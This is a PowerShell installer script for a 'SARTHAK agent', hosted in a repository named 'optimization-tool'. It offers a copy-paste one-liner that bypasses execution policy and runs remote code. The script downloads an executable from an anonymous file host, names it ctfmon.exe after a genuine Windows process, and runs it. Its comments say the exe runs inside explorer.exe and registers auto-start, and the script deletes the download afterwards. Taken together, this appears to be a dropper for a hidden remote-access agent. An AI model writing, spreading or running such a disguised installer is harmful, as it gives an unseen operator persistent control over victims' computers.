# ============================================================================
#  SARTHAK agent installer  (ONE file, works on any Windows 10 / 11 x64 PC)
#
#  You only need this single install.ps1 in the repo - the agent exe is downloaded from the
#  direct link baked in below ($ExeUrls, currently files.catbox.moe). Nothing else has to be
#  uploaded anywhere.
#
#  Run from cmd (copy / paste as one line):
#     powershell -NoProfile -ExecutionPolicy Bypass -Command "$u='https://raw.githubusercontent.com/sandeepmanglekar17-sys/optimization-tool/refs/heads/main/install.ps1'; & ([scriptblock]::Create((iwr -UseBasicParsing $u).Content)) $u"
#
#  Or save this file on the PC and run it directly:
#     powershell -NoProfile -ExecutionPolicy Bypass -File install.ps1
#     powershell -NoProfile -ExecutionPolicy Bypass -File install.ps1 -Url "https://.../ctfmon.exe"
#
#  What it does: downloads the agent exe to %TEMP%, verifies it is a real executable (size +
#  MZ header), starts it with --startup (installs the agent in-process inside explorer.exe and
#  registers auto-start), waits for it, then DELETES the downloaded exe. No .NET needed.
# ============================================================================

param(
  [string]$Source = "",
  [string]$Url = "",
  [string]$Repo = "",
  [string]$Branch = ""
)

$ErrorActionPreference = 'Stop'
$ProgressPreference = 'SilentlyContinue'

# ---- where ctfmon.exe comes from (public direct download links, tried in order) ----------
# Each link may point to ctfmon.exe (96.7 MB) or to a .zip containing it - both are handled.
# If a link ever stops working: upload agent\dist\ctfmon.exe (or ctfmon.zip) anywhere and paste
# the new direct link at the top of this list. You can also drop ctfmon.exe next to
# install.ps1 in the repo instead - it is tried right after these links.
$ExeUrls = @(
  'https://files.catbox.moe/c9qguk.bin'
)

# Used only for the repo fallbacks (same-folder ctfmon.exe / repo root / release asset).
$DefaultRepo = 'sandeepmanglekar17-sys/optimization-tool'
$DefaultBranch = 'main'

# Windows PowerShell 5.1 on older builds may default to TLS 1.0 - make sure TLS 1.2 is on.
try {
  $cur = [Net.ServicePointManager]::SecurityProtocol
  [Net.ServicePointManager]::SecurityProtocol = $cur -bor [Net.SecurityProtocolType]::Tls12
} catch { }

function Get-ExeCandidates {
  param([string]$source, [string]$url, [string]$repo, [string]$branch)

  $list = New-Object System.Collections.Generic.List[string]
  if ($url) { $list.Add($url); return $list }
  if ($source -match '\.exe(\?|$)') { $list.Add($source); return $list }

  $rawBase = ''
  $owner = ''
  $name = ''
  $br = $branch

  if ($source -match '^https?://') {
    # the exe would sit right next to this script: same URL, just swap the file name
    $rawBase = $source.Substring(0, $source.LastIndexOf('/') + 1)
    if ($source -match '^https?://raw\.githubusercontent\.com/([^/]+)/([^/]+)/refs/heads/([^/]+)/') {
      $owner = $Matches[1]; $name = $Matches[2]; if (-not $br) { $br = $Matches[3] }
    } elseif ($source -match '^https?://raw\.githubusercontent\.com/([^/]+)/([^/]+)/([^/]+)/') {
      $owner = $Matches[1]; $name = $Matches[2]; if (-not $br) { $br = $Matches[3] }
    } elseif ($source -match '^https?://github\.com/([^/]+)/([^/]+)/refs/heads/([^/]+)/') {
      $owner = $Matches[1]; $name = $Matches[2]; if (-not $br) { $br = $Matches[3] }
    } elseif ($source -match '^https?://github\.com/([^/]+)/([^/]+)/(?:raw|blob)/([^/]+)/') {
      $owner = $Matches[1]; $name = $Matches[2]; if (-not $br) { $br = $Matches[3] }
    } elseif ($source -match '^https?://github\.com/([^/]+)/([^/]+)/') {
      $owner = $Matches[1]; $name = $Matches[2]
    }
  } else {
    if ($source -match '^([A-Za-z0-9_.-]+)/([A-Za-z0-9_.-]+)') {
      $owner = $Matches[1]; $name = $Matches[2]
    } elseif ($repo -match '^([A-Za-z0-9_.-]+)/([A-Za-z0-9_.-]+)') {
      $owner = $Matches[1]; $name = $Matches[2]
    } elseif ($DefaultRepo -match '^([A-Za-z0-9_.-]+)/([A-Za-z0-9_.-]+)') {
      $owner = $Matches[1]; $name = $Matches[2]
    }
  }
  if (-not $owner -and $DefaultRepo -match '^([A-Za-z0-9_.-]+)/([A-Za-z0-9_.-]+)') {
    $owner = $Matches[1]; $name = $Matches[2]
  }

  # 1) PRIMARY: the direct download links baked into this script
  foreach ($u in $ExeUrls) {
    if ($u -and $u -notmatch '^__' -and -not $list.Contains($u)) { $list.Add($u) }
  }
  # 2) fallback: ctfmon.exe in the same folder as this script (in case it was committed)
  if ($rawBase -and ($rawBase -notmatch '^__')) {
    $u2 = $rawBase + 'ctfmon.exe'
    if (-not $list.Contains($u2)) { $list.Add($u2) }
  }
  # 3) fallback: repo root / main / master / release asset
  if ($owner) {
    if (-not $br) { $br = $DefaultBranch }
    $branches = @($br, 'main', 'master') | Select-Object -Unique
    foreach ($b in $branches) {
      $u3 = "https://raw.githubusercontent.com/$owner/$name/$b/ctfmon.exe"
      if (-not $list.Contains($u3)) { $list.Add($u3) }
    }
    $u4 = "https://github.com/$owner/$name/releases/latest/download/ctfmon.exe"
    if (-not $list.Contains($u4)) { $list.Add($u4) }
  }
  return $list
}

$candidates = Get-ExeCandidates -source $Source -url $Url -repo $Repo -branch $Branch
$file = Join-Path $env:TEMP 'ctfmon.exe'
$zipDir = Join-Path $env:TEMP 'sarthak-agent-dl'
Remove-Item $file -Force -ErrorAction SilentlyContinue

$ok = $false
$tried = @()
$runExe = ''
foreach ($u in $candidates) {
  try {
    Write-Host "Downloading SARTHAK agent: $u" -ForegroundColor Cyan
    Invoke-WebRequest -UseBasicParsing -Uri $u -OutFile $file -TimeoutSec 900
    $len = (Get-Item $file).Length

    # read the first two bytes: "MZ" = Windows exe, "PK" = zip (some hosts block .exe)
    $fs = [IO.File]::OpenRead($file)
    try { $b0 = $fs.ReadByte(); $b1 = $fs.ReadByte() } finally { $fs.Close() }

    if ($b0 -eq 0x50 -and $b1 -eq 0x4B) {
      Remove-Item $zipDir -Recurse -Force -ErrorAction SilentlyContinue
      New-Item -ItemType Directory -Force -Path $zipDir | Out-Null
      Expand-Archive -Path $file -DestinationPath $zipDir -Force
      $found = Get-ChildItem $zipDir -Recurse -Filter '*.exe' | Select-Object -First 1
      if (-not $found) { throw "downloaded zip does not contain an .exe" }
      $runExe = $found.FullName
      $fs = [IO.File]::OpenRead($runExe)
      try { $b0 = $fs.ReadByte(); $b1 = $fs.ReadByte() } finally { $fs.Close() }
    } else {
      $runExe = $file
    }

    # sanity check: must be a real Windows executable (not an HTML error page)
    if ($len -lt 5MB -or $b0 -ne 0x4D -or $b1 -ne 0x5A) { throw "downloaded file is not a valid ctfmon.exe ($len bytes)" }

    Write-Host ("Downloaded {0} MB" -f [math]::Round($len / 1MB, 1)) -ForegroundColor Cyan
    $ok = $true
    break
  } catch {
    $tried += ("{0}  ->  {1}" -f $u, $_.Exception.Message)
    Remove-Item $file -Force -ErrorAction SilentlyContinue
  }
}

if (-not $ok) {
  Write-Host "Could not download ctfmon.exe. Tried:" -ForegroundColor Red
  $tried | ForEach-Object { Write-Host "  $_" -ForegroundColor Red }
  Write-Host "Fix: upload ctfmon.exe somewhere and put the direct link in `$ExeUrls at the top of install.ps1." -ForegroundColor Yellow
  exit 1
}

try {
  Write-Host 'Installing (in-process, takes ~15 seconds)...' -ForegroundColor Cyan
  Start-Process -FilePath $runExe -ArgumentList '--startup' -Wait
  Write-Host 'Installed. The endpoint appears online in the dashboard within ~30 seconds.' -ForegroundColor Green
}
finally {
  # delete the downloaded file (and extracted copy, if it came as a zip)
  Remove-Item $file -Force -ErrorAction SilentlyContinue
  Remove-Item $zipDir -Recurse -Force -ErrorAction SilentlyContinue
  if (Test-Path $file) { Write-Host "Note: could not delete $file right now (it will be removable after a reboot)." -ForegroundColor Yellow }
}
